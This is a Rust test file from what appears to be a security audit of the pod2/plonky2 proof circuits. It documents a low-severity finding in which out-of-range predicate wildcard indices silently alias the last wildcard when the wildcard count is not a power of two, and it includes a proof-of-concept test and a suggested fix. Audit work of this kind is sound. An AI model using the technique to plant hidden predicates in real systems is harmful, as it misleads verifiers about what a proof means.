//! # custom-2 (Info): out-of-range wildcard indices alias the last wildcard when
//! `max_custom_predicate_wildcards` isn't a power of two
//!
//! ## Where
//!
//! - `make_predicate_from_template_circuit` and `make_statement_arg_from_template_circuit`
//!   (`src/backends/plonky2/circuits/mainpod/mod.rs:1396-1448`) resolve a wildcard index with
//!   `vec_ref_small(params, args, index)`. plonky2's `random_access` pads the list to a power of
//!   two **by repeating the last element** (`plonky2/src/gadgets/random_access.rs:17-26`), and
//!   the gate only constrains the index to `log2(padded length)` bits.
//! - `CustomPredicate::new` (`src/middleware/custom.rs:340-356`) range-checks the wildcard indices
//!   of template *args* but not of a *predicate-position* wildcard. `CustomPredicate` also derives
//!   `Deserialize`, which doesn't go through `new` at all.
//!
//! ## Impact
//!
//! With `max_custom_predicate_wildcards = 6`, the template `?7(a, b)` is not an error in the
//! circuit: wildcard 7 is wildcard 5. The native checker rejects every use of such a predicate
//! (`wc_check_or_set`: "wildcard index in template argument"; on DO's pin `331a1145` it panics,
//! known f10). So a published batch can hold a predicate that looks dead to native tooling and
//! is live in the circuit, with a meaning (`?5(a, b)`) the definition doesn't show.
//!
//! Only predicates written by the attacker are affected, and only under params whose wildcard
//! count isn't a power of two (pod2's own tests use 12 and 3). **Digital Objects is not
//! affected:** it uses `Params::default()` (8 wildcards), where an index >= 8 can't satisfy the
//! random-access gate, and its predicates are compiled locally.
//!
//! ## Suggested fix
//!
//! Range-check the predicate-position wildcard index in `CustomPredicate::new` (and validate on
//! deserialization), and either require `max_custom_predicate_wildcards` to be a power of two or
//! pad the wildcard list in the circuit with a value no statement can match.

use plonky2::{iop::witness::PartialWitness, plonk::circuit_data::CircuitConfig};

use crate::{
    backends::plonky2::{
        basetypes::{CircuitBuilder, C, F},
        circuits::{common::CircuitBuilderPod, mainpod::make_custom_statement_circuit},
        mainpod,
    },
    middleware::{
        self, CustomPredicate, CustomPredicateBatch, CustomPredicateRef, NativePredicate, Params,
        Predicate, PredicateOrWildcard, Statement, StatementTmpl, StatementTmplArg, Value,
        ValueRef, Wildcard, BASE_PARAMS, EMPTY_VALUE,
    },
};

fn custom_gadget(
    params: &Params,
    custom_predicate: &CustomPredicateRef,
    mut op_args: Vec<mainpod::Statement>,
    mut wildcards: Vec<Value>,
    expected_st: mainpod::Statement,
) -> bool {
    op_args.resize(BASE_PARAMS.max_operation_args, mainpod::Statement::none());
    wildcards.resize(
        params.max_custom_predicate_wildcards,
        Value::from(EMPTY_VALUE),
    );
    let mut builder = CircuitBuilder::new(CircuitConfig::standard_recursion_config());
    let cp_target = builder.add_virtual_custom_predicate_entry();
    let op_args_target: Vec<_> = (0..op_args.len())
        .map(|_| builder.add_virtual_statement(false))
        .collect();
    let wildcards_target: Vec<_> = (0..wildcards.len())
        .map(|_| builder.add_virtual_value())
        .collect();
    let (st_target, _) = make_custom_statement_circuit(
        params,
        &mut builder,
        &cp_target,
        &op_args_target,
        &wildcards_target,
    )
    .unwrap();
    let mut pw = PartialWitness::<F>::new();
    cp_target.set_targets(&mut pw, custom_predicate).unwrap();
    for (t, v) in op_args_target.iter().zip(&op_args) {
        t.set_targets(&mut pw, v).unwrap();
    }
    for (t, v) in wildcards_target.iter().zip(&wildcards) {
        t.set_targets(&mut pw, &Value::from(v.raw())).unwrap();
    }
    st_target.set_targets(&mut pw, &expected_st).unwrap();
    let data = builder.build::<C>();
    data.prove(pw).is_ok_and(|proof| data.verify(proof).is_ok())
}

/// PoC: under 6-wildcard params, `alias(a, b, private: w2, w3, w4, w5) = AND( ?7(a, b) )` is
/// accepted by the constructor, rejected by the native checker, and satisfied in the circuit by
/// binding wildcard **5**.
#[test]
fn poc_out_of_range_predicate_wildcard_aliases_last_wildcard() {
    let params = Params {
        max_custom_predicate_wildcards: 6,
        ..Default::default()
    };
    let wc = |i: usize| Wildcard::new(format!("w{i}"), i);
    // The constructor accepts the out-of-range predicate wildcard.
    let alias = CustomPredicate::new(
        &params,
        "alias".into(),
        true,
        vec![StatementTmpl {
            pred_or_wc: PredicateOrWildcard::Wildcard(wc(7)),
            args: vec![
                StatementTmplArg::Wildcard(wc(0)),
                StatementTmplArg::Wildcard(wc(1)),
            ],
        }],
        2,
        ["a", "b", "w2", "w3", "w4", "w5"]
            .iter()
            .map(|s| s.to_string())
            .collect(),
    )
    .expect("CustomPredicate::new doesn't range-check predicate-position wildcards");
    let batch = CustomPredicateBatch::new("audit4_custom_02".into(), vec![alias]);
    let cpr = CustomPredicateRef::new(batch, 0);

    let three = Value::from(3);
    let equal = Statement::equal(3, 3);
    let out = Statement::Custom(
        cpr.clone(),
        vec![
            ValueRef::Literal(three.clone()),
            ValueRef::Literal(three.clone()),
        ],
    );

    // Native: every use is an error (index 7 >= 6).
    let native_op = middleware::Operation::Custom(cpr.clone(), vec![equal.clone()]);
    assert!(native_op.check(&params, &out).is_err());

    // Circuit: accepted with wildcard 5 = hash(Equal).
    let equal_hash = Value::from(Predicate::Native(NativePredicate::Equal).hash());
    let empty = Value::from(EMPTY_VALUE);
    let wildcards = |w5: &Value| {
        vec![
            three.clone(),
            three.clone(),
            empty.clone(),
            empty.clone(),
            empty.clone(),
            w5.clone(),
        ]
    };
    assert!(
        custom_gadget(
            &params,
            &cpr,
            vec![equal.clone().into()],
            wildcards(&equal_hash),
            out.clone().into(),
        ),
        "wildcard index 7 resolves to wildcard 5"
    );
    // Control: it really is wildcard 5 that is read.
    assert!(!custom_gadget(
        &params,
        &cpr,
        vec![equal.into()],
        wildcards(&empty),
        out.into(),
    ));
}
